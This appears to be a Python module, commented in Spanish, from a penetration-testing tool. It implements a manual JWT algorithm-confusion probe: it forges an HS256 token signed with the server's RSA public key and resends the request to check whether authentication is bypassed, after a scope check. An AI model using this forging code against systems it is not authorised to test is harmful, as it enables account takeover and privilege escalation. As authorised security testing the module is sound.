"""Prueba de JWT Algorithm Confusion (RS256 -> HS256): el ataque
clasico contra validadores de JWT que aceptan MAS de un algoritmo sin
fijar explicitamente cual esperan. Si un servidor firma tokens
legitimos con RSA (RS256, asimetrico: clave privada para firmar, clave
PUBLICA para verificar) pero su validador tambien acepta HS256
(simetrico: la MISMA clave para firmar y verificar), un atacante puede:

1. Conseguir la clave PUBLICA RSA (casi siempre publicada a proposito,
   en un endpoint JWKS o en la configuracion del servicio - no es un
   secreto).
2. Reconstruir el mismo header+payload de un token legitimo, cambiando
   solo `alg` a HS256.
3. Firmar ese token con HMAC-SHA256 usando los BYTES de la clave
   publica RSA como si fueran el secreto HMAC.

Si el validador del servidor usa esa misma clave publica para verificar
(porque no distingue "verificar con esta clave publica como RSA" de
"verificar con este valor como secreto HMAC"), el token forjado pasa -
el atacante nunca necesito la clave privada, y puede poner cualquier
payload (ej. cambiar el usuario o el rol a admin).

Esto es una PRUEBA MANUAL (como Session Fixation/Race Condition/Rate
Limiting), no una regla pasiva: necesita que el analista provea la
clave publica y confirme el reenvio, nunca se dispara sola.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
from dataclasses import dataclass

import httpx

from vulnforge.core.scanner.jwt_analysis import decode_jwt_unverified
from vulnforge.core.scope_manager import ScopeManager

_RSA_ALGS = {"rs256", "rs384", "rs512"}
_HASH_BY_HMAC_ALG = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


@dataclass
class JwtAlgConfusionResult:
    ran: bool
    forged_token: str | None = None
    status_code: int | None = None
    bypass_likely: bool = False
    note: str = ""


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def forge_hs256_token(original_token: str, public_key_pem: bytes, hmac_alg: str = "HS256") -> str | None:
    """Reconstruye el token con alg=HS256 (u otro HMAC), firmado con la
    clave publica RSA como secreto. Devuelve None si el token original
    no es valido o no usa un algoritmo RSA."""
    decoded = decode_jwt_unverified(original_token)
    if decoded is None:
        return None
    alg = (decoded.header.get("alg") or "").lower()
    if alg not in _RSA_ALGS:
        return None

    hasher = _HASH_BY_HMAC_ALG.get(hmac_alg.upper())
    if hasher is None:
        return None

    forged_header = dict(decoded.header)
    forged_header["alg"] = hmac_alg.upper()
    header_b64 = _b64url_encode(json.dumps(forged_header, separators=(",", ":")).encode("utf-8"))
    payload_b64 = _b64url_encode(json.dumps(decoded.payload, separators=(",", ":")).encode("utf-8"))
    signing_input = f"{header_b64}.{payload_b64}".encode("ascii")
    signature = hmac.new(public_key_pem, signing_input, hasher).digest()
    signature_b64 = _b64url_encode(signature)
    return f"{header_b64}.{payload_b64}.{signature_b64}"


def _substitute_token(value: str, original_token: str, forged_token: str) -> str:
    return value.replace(original_token, forged_token) if original_token in value else value


def probe_jwt_alg_confusion(
    scope_manager: ScopeManager,
    method: str,
    url: str,
    headers: dict,
    body: str,
    original_token: str,
    public_key_pem: bytes,
    timeout: float = 15.0,
    verify_tls: bool = True,
    transport: httpx.BaseTransport | None = None,
) -> JwtAlgConfusionResult:
    decision = scope_manager.check(url)
    if not decision.allowed:
        return JwtAlgConfusionResult(ran=False, note=f"Fuera de alcance: {decision.reason}")

    forged_token = forge_hs256_token(original_token, public_key_pem)
    if forged_token is None:
        return JwtAlgConfusionResult(
            ran=False,
            note="El token no parece un JWT valido firmado con RS256/RS384/RS512 - nada que forjar.",
        )

    forged_headers = {
        name: _substitute_token(value, original_token, forged_token) for name, value in (headers or {}).items()
    }
    forged_body = _substitute_token(body or "", original_token, forged_token)

    content = forged_body.encode("utf-8") if forged_body else None
    try:
        with httpx.Client(
            verify=verify_tls, follow_redirects=False, timeout=timeout, transport=transport
        ) as client:
            response = client.request(method, url, headers=forged_headers, content=content)
    except httpx.HTTPError as exc:
        return JwtAlgConfusionResult(ran=False, forged_token=forged_token, note=f"No se pudo reenviar: {exc}")

    bypass_likely = 200 <= response.status_code < 300
    if bypass_likely:
        note = (
            f"La solicitud con el token forjado (alg=HS256, firmado con la clave publica RSA) "
            f"devolvio {response.status_code} - el servidor parece aceptar HS256 ademas de RS256 "
            "sin fijar el algoritmo esperado. Verificar manualmente que la respuesta corresponda "
            "a una sesion autenticada real (no un 200 generico de error)."
        )
    else:
        note = (
            f"La solicitud con el token forjado devolvio {response.status_code} - no hay indicio de "
            "que el servidor acepte HS256 con la clave publica como secreto."
        )

    return JwtAlgConfusionResult(
        ran=True, forged_token=forged_token, status_code=response.status_code, bypass_likely=bypass_likely, note=note,
    )
